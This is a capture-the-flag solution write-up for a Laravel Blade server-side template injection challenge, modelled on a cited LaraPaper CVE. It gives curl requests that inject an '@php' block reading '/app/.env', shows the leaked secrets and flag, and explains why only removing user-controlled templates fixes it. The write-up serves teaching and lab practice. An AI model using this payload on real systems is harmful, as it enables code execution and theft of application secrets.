# Paperdesk — solution

```
rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```

This one is modelled on **CVE-2026-149204** (LaraPaper < 0.46.0), where
`DisplayUpdateController` did exactly this:

```php
$view = Blade::render($request->input('markup'));
```

## 1. The sink

`blade_render()` in this app is the same call: compile the markup with
`BladeCompiler::compileString()`, then evaluate the result. Blade is not an
interpreter over a sandboxed AST — it is a *compiler*. `{{ ... }}` becomes
`<?php echo e(...); ?>` and the `@php ... @endphp` directive becomes a raw
`<?php ... ?>` block. Whatever the operator writes inside `@php` runs.

## 2. The request

```bash
curl -s -X POST http://host:8084/api/register \
     -H 'Content-Type: application/json' \
     -d '{"email":"ctf@example.com","password":"hunter2hunter2"}'
# {"api_token":"..."}

curl -s -X POST http://host:8084/api/devices \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"name":"eink"}'
# {"device_id":1}

curl -s -X POST http://host:8084/api/display/update \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"device_id":1,"markup":"@php echo file_get_contents(\'/app/.env\'); @endphp"}'
```

The response carries the rendered view, which is the file:

```
APP_NAME=paperdesk
APP_KEY=base64:...
DB_DSN=sqlite:/var/lib/paperdesk/paperdesk.sqlite
PLATFORM_SECRET=rectf26{bl4d3_c0mp1l3s_wh4t_y0u_g1v3_1t}
```

`solution/solve.py` runs the three calls in order.

## 3. Why "the whole point" is not a filter

A tempting reading is "escape the markup". That cannot work: the operator is
*supposed* to supply markup, and markup is code once a compiler is involved.
The only correct fix is to render a template the operator does not control, or
to render in a sandbox where PHP cannot run — the upstream fix moved the markup
behind a fixed set of templates and removed the raw-expression path (CVE says
CWE-1336, *improper neutralization of special elements used in a template
engine*).

## 4. Reproducing

```bash
docker compose up -d --build
python3 solution/solve.py --url http://127.0.0.1:8084
```

## References

* CVE-2026-149204 — LaraPaper < 0.46.0, `Blade::render()` on user markup
  (CWE-1336), with the vulnerable controller linked from the advisory:
  <https://nvd.nist.gov/vuln/detail/CVE-2026-149204>
  and <https://github.com/usetrmnl/larapaper/security/advisories/GHSA-8242-j995-x55j>
* The vulnerable line itself, at the 0.45.1 tag:
  <https://github.com/usetrmnl/larapaper/blob/0.45.1/app/Http/Controllers/Api/DisplayUpdateController.php>
* Laravel Blade documentation, `@php` and `Blade::render()`:
  <https://laravel.com/docs/11.x/blade#rendering-blade-fragments>
* OWASP, *Server-Side Template Injection*:
  <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection>
* PortSwigger research, *Server-side template injection* (why templating is a
  code-execution surface by construction):
  <https://portswigger.net/web-security/server-side-template-injection>
